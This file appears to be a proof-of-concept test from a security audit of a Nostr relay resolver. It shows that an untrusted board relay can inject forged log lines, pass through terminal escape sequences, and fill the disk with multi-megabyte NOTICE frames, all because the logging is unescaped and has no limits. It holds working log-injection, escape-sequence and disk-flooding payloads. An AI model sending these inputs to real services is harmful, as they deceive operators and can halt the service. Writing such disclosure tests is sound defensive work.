// LOW/MEDIUM. RelayPool logs every NOTICE from every board relay verbatim (src/board/nostr.mjs
// `board relay ${url}: ${a}`), with no size limit, no rate limit and no escaping. Board relays are
// untrusted by design (public Nostr relays). One relay can therefore
//   - forge log lines: a NOTICE with a newline and a timestamped "[resolver]" line is printed as a
//     separate, real-looking entry (fake "claimed" lines, fake errors that trigger an operator's
//     runbook, or terminal escape sequences);
//   - fill the disk: frames up to about 128 MB are accepted by Node's WebSocket client and each
//     is written to the log as one line. When stdout goes to a file without rotation, a disk that
//     fills stops the state writes, and with them the claims (poc-save-failure-blocks-claim).
// IceRoot relay error bodies reach the log the same way (NodeApiError "not JSON: <body>").
import { test } from "node:test";
import assert from "node:assert/strict";
import { setup, logs, sleep } from "../../test/helpers/resolver-harness.mjs";
import { hostileRelay, say } from "./_lib.mjs";
import { startRelay } from "../../src/relay/server.mjs";

test("a board relay forges resolver log lines and writes megabytes per NOTICE", { timeout: 120_000 }, async () => {
  const evil = await hostileRelay();
  const relay = await startRelay({ port: 0 });
  const env = await setup({ relay, config: { board: { relays: [relay.url, evil.url] } } });
  try {
    await sleep(500);
    const forged = "ok\n2026-12-24T12:00:00.000Z [resolver] sell 1a2b3c4d: claimed the user's ROOT, tx 9f8e7d6c5b";
    evil.notice(forged);
    evil.notice("\u001b[2J\u001b[31mterminal escape\u001b[0m");
    const big = "A".repeat(8 * 1024 * 1024);
    for (let i = 0; i < 4; i++) evil.notice(big);
    await sleep(1500);
    const hit = logs.find((l) => l.includes("claimed the user's ROOT, tx 9f8e7d6c5b"));
    assert.ok(hit && hit.split("\n").length === 2, "the NOTICE was logged with its newline: two lines on output");
    assert.ok(logs.some((l) => l.includes("\u001b[2J")), "escape sequences pass through");
    const bytes = logs.filter((l) => l.includes("AAAA")).reduce((a, l) => a + l.length, 0);
    assert.ok(bytes >= 32 * 1024 * 1024, "32 MB of log from four frames");
    say(`log injection: forged line printed as its own entry; ${Math.round(bytes / 1e6)} MB logged from 4 NOTICE frames`);
  } finally {
    evil.close();
    await env.close();
  }
});
